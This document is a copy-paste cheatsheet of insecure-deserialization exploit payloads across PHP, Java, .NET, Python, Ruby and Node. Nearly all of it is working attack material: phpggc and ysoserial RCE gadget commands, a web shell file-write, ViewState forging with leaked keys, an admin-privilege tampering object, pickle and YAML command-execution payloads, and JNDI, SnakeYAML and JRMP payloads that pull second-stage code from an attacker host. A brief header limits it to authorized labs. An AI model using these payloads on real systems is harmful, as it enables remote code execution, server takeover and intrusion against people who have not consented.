# Payload & Gadget Cheatsheet

Copy-paste recipes. Replace `‹…›` placeholders; use **own-infra callback hosts** and
benign commands (`id`, `nslookup ‹ID›.oast.site`). **RCE gadget generation/use is for
lab/authorized targets only.** Legend: `‹…›` placeholder · `▸` · `⚑` · `★`.

---

## PHP — phpggc

```bash
# Discover
phpggc -l                         # all chains
phpggc -l laravel                 # filter by framework
phpggc -i Monolog/RCE1            # details: version range + vector (__destruct, __toString…)

# Generate (three RCE arg styles depending on chain Type)
phpggc Symfony/RCE1 id                     # RCE (Command)
phpggc Symfony/RCE2 'phpinfo();'           # RCE (PHP code)
phpggc Symfony/RCE4 system id              # RCE (Function call)
phpggc Monolog/RCE1 assert 'phpinfo()'     # Monolog (library-only, very portable)
phpggc Laravel/RCE9 system id              # Laravel (brittle per-version)

# Encoding / reliability
phpggc -f Monolog/RCE1 system id           # --fast-destruct (recommended for __destruct)
phpggc -b Monolog/RCE1 system id           # base64 output
phpggc -s Monolog/RCE1 system id           # soft URL-encode (keeps null bytes safe + readable)
phpggc -n O Monolog/RCE1 system id         # add '+' to O: (bypass O:[0-9]+ regex)
phpggc -u -b Monolog/RCE1 system id        # chain encoders (order matters)

# File write (no RCE gadget needed)
echo 'shell' > /tmp/data
phpggc swiftmailer/fw1 /var/www/html/sh.php /tmp/data

# PHAR for phar:// sinks (file_exists/fopen/getimagesize/md5_file on a phar:// path)
phpggc -p phar -o /tmp/evil.phar Monolog/RCE1 system id
phpggc -p zip  -o /tmp/evil.zip.phar Monolog/RCE1 system id
phpggc -pj dummy.jpg -o /tmp/evil.jpg Monolog/RCE1 system id    # JPEG/PHAR polyglot

# Context wrapper (sink expects $data['message'], not top value)
phpggc -w /tmp/wrapper.php slim/rce1 system id

# Verify a chain against the target's version locally
cd some_app && phpggc monolog/rce2 --test-payload      # exit 0 = triggered
```

**▸ Hand-rolled PHP object (tamper / privesc, no tool):**
```php
// scratch.php — serialize then deliver the output string
class User { public $name='admin'; public $isAdmin=true; }
echo serialize(new User());   // O:4:"User":2:{s:4:"name";s:5:"admin";s:7:"isAdmin";b:1;}
// protected prop => s:4:"\0*\0x"  ;  private $x in Foo => s:6:"\0Foo\0x"
```

---

## Java — ysoserial

```bash
# Blind detection FIRST (JRE-only, no RCE) ★
java -jar ysoserial.jar URLDNS 'http://‹ID›.‹collab›.oast.site/' | base64 -w0

# RCE by library present on the classpath
java -jar ysoserial.jar CommonsCollections1 'id' | base64 -w0     # commons-collections 3.1
java -jar ysoserial.jar CommonsCollections5 'id'                  # filter-resistant trigger
java -jar ysoserial.jar CommonsCollections2 'id'                  # commons-collections4 4.0
java -jar ysoserial.jar CommonsBeanutils1 'id'                    # beanutils (no CC)
java -jar ysoserial.jar Spring1 'id'                              # spring 4.x
java -jar ysoserial.jar Groovy1 'id'                              # groovy 2.3.x
java -jar ysoserial.jar Jdk7u21 'id'                              # JRE-only (no library)

# Raw to file / into a cookie
java -jar ysoserial.jar CommonsCollections6 'nslookup ‹ID›.oast.site' > p.bin
base64 -w0 p.bin           # paste as the cookie/param value

# JRMP pivot (foothold → outbound RMI → second-stage gadget)
java -cp ysoserial.jar ysoserial.exploit.JRMPListener 1099 CommonsCollections1 'id'
java -jar ysoserial.jar JRMPClient '‹your-host›:1099' | base64 -w0

# RMI registry exploit sub-command
java -cp ysoserial.jar ysoserial.exploit.RMIRegistryExploit ‹host› 1099 CommonsCollections1 'id'
```

**▸ SnakeYAML (`yaml.load`, CVE-2022-1471):**
```yaml
!!javax.script.ScriptEngineManager [!!java.net.URLClassLoader [[!!java.net.URL ["http://‹YOUR-HOST›/"]]]]
```
Serve a JAR exposing a `ScriptEngineFactory` at `‹YOUR-HOST›` (e.g. via
`artsploit/yaml-payload`).

**▸ Jackson / fastjson polymorphic (`enableDefaultTyping`/`@type`):**
```json
["com.sun.rowset.JdbcRowSetImpl",{"dataSourceName":"ldap://‹YOUR-HOST›/o","autoCommit":true}]
```

**▸ JNDI payload server (marshalsec):**
```bash
java -cp marshalsec.jar marshalsec.jndi.LDAPRefServer http://‹YOUR-HOST›/#Exploit 1389
# host Exploit.class at http://‹YOUR-HOST›/Exploit.class
```

---

## .NET — ysoserial.net

```powershell
# BinaryFormatter (cookie/param)
ysoserial.exe -g TypeConfuseDelegate -f BinaryFormatter -o base64 -c "nslookup ‹ID›.oast.site"

# ViewState — MAC disabled
ysoserial.exe -g TypeConfuseDelegate -f ObjectStateFormatter -o base64 -c "‹cmd›"

# ViewState — known/leaked machineKey (sign a valid payload)
ysoserial.exe -p ViewState -g TypeConfuseDelegate -c "‹cmd›" ^
  --generator=‹__VIEWSTATEGENERATOR› ^
  --validationkey=‹HEXKEY› --validationalg=SHA1 ^
  --decryptionkey=‹HEX› --decryptionalg=AES

# Json.NET TypeNameHandling != None
ysoserial.exe -g ObjectDataProvider -f Json.Net -o raw -c "‹cmd›"

# SoapFormatter / NetDataContract / LosFormatter / DataContractSerializer
ysoserial.exe -g ObjectDataProvider -f DataContractSerializer -o base64 -c "‹cmd›"

ysoserial.exe -h        # gadget↔formatter compatibility matrix
```
⚑ ViewState RCE often returns a generic `500` even on success — confirm via the OOB
callback, not the HTTP body.

**▸ Json.NET `$type` object (manual):**
```json
{"$type":"System.Windows.Data.ObjectDataProvider, PresentationFramework",
 "MethodName":"Start","ObjectInstance":{"$type":"System.Diagnostics.Process, System",
 "StartInfo":{"$type":"System.Diagnostics.ProcessStartInfo, System",
 "FileName":"cmd","Arguments":"/c nslookup ‹ID›.oast.site"}}}
```

---

## Python — pickle / PyYAML

```python
# pickle __reduce__ — RCE (lab/authorized)
import pickle, os, base64
class E:
    def __reduce__(self): return (os.system, ('id',))
print(base64.b64encode(pickle.dumps(E())).decode())

# pickle — DNS-only blind proof (no shell command)
class P:
    def __reduce__(self):
        import socket
        return (socket.gethostbyname, ('‹ID›.oast.site',))

# Inspect an unknown pickle SAFELY (never loads() it)
# python3 -I -m pickletools file.pkl
```
```yaml
# PyYAML yaml.load / unsafe_load / full_load
!!python/object/apply:os.system ["id"]
!!python/object/apply:subprocess.check_output [["id"]]
```
```json
// jsonpickle
{"py/object":"__main__.X","py/reduce":[{"py/function":"os.system"},["id"]]}
```

---

## Ruby — Marshal / YAML / Oj

```ruby
# Deliver base64(Marshal.dump(gadget)); generate the gadget from the published
# elttam universal chain PoC (2.x or 3.3–4.0), then:
require 'base64'
puts Base64.strict_encode64(Marshal.dump(payload))   # payload = universal gadget object
```
```yaml
# YAML.load / Psych (pre-3.1 unsafe) — object tags reach the same universal gadgets
--- !ruby/object:Gem::Installer {}
```
```ruby
# ERB SSTI bridge (reached from a deserialized object's to_s)
<%= system('id') %>
```
⚑ Use the maintained PoC from the elttam posts to build the Marshal/YAML object; the
chain is long and version-specific — don't hand-type it.

---

## Node — node-serialize / funcster

```json
{"rce":"_$$ND_FUNC$$_function(){require('child_process').exec('nslookup ‹ID›.oast.site')}()"}
```
⚑ The trailing `()` makes it an IIFE that runs on `unserialize()`. Base64/URL-encode for
cookie transport.
```json
// prototype-pollution adjacency (chains to RCE via a downstream gadget)
{"__proto__":{"shell":"/proc/self/exe","NODE_OPTIONS":"--require /tmp/x.js"}}
```

---

## Transport / encoding quick ref

```bash
echo -n '‹payload›' | base64 -w0                 # base64
echo -n '‹payload›' | base64 -w0 | jq -sRr @uri  # base64 then URL-encode
python3 -c "import gzip,base64,sys;sys.stdout.write(base64.b64encode(gzip.compress(open('p.bin','rb').read())).decode())"  # gzip+b64
```
⚑ Match the app's exact wrapping: if the original cookie was `base64(gzip(x))`, your
payload must be too. Diff your encoding pipeline against the decoded original.

## Key references

- [frohoff/ysoserial](https://github.com/frohoff/ysoserial) · [ambionics/phpggc](https://github.com/ambionics/phpggc) · [pwntester/ysoserial.net](https://github.com/pwntester/ysoserial.net)
- [mbechler/marshalsec](https://github.com/mbechler/marshalsec) · [artsploit/yaml-payload](https://github.com/artsploit/yaml-payload)
- [PayloadsAllTheThings — Insecure Deserialization](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Insecure%20Deserialization)
